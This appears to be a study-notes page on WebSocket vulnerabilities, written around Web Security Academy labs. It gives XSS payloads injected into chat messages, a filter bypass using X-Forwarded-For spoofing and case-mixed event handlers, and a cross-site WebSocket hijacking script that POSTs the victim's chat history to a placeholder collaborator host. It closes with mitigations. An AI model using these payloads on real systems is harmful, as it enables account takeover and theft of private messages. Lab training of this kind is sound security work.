[Home](../README.md) / [All topics](README.md) / Browser attacks

# WebSocket vulnerabilities

> **In plain words:** Problems in live, two-way connections such as chat.

## What it is

A WebSocket keeps a connection open so the browser and server can send messages at any time. It is used for chat and streaming. Burp shows the messages under **Proxy > WebSockets history**.

## Lab techniques

### 1. Change a message

1. Send a chat message and intercept it.
2. Replace the text. The alert appears in the support agent's browser:

```html
<img src=1 onerror='alert(1)'>
```

### 2. Change the handshake

1. The first payload is blocked, and so is your IP address.
2. Reconnect with a different address in a header:

```http
X-Forwarded-For: 1.1.1.1
```

3. Use mixed letters and backticks to pass the filter:

```html
<img src=1 oNeRrOr=alert`1`>
```

### 3. Cross-site WebSocket hijacking

The handshake relies only on cookies, so another site can open the connection as the victim. Put this on the exploit server:

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() {
  ws.send("READY");
};
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: event.data});
};
</script>
```

The victim's chat history arrives in Collaborator and may contain a password.

## Mitigation

- Use `wss://` (encrypted), not `ws://`.
- Protect the handshake against CSRF.
- Validate data on both the server and the client.

---

Previous: [Prototype pollution](26-prototype-pollution.md) | Next: [Directory traversal](28-directory-traversal.md)
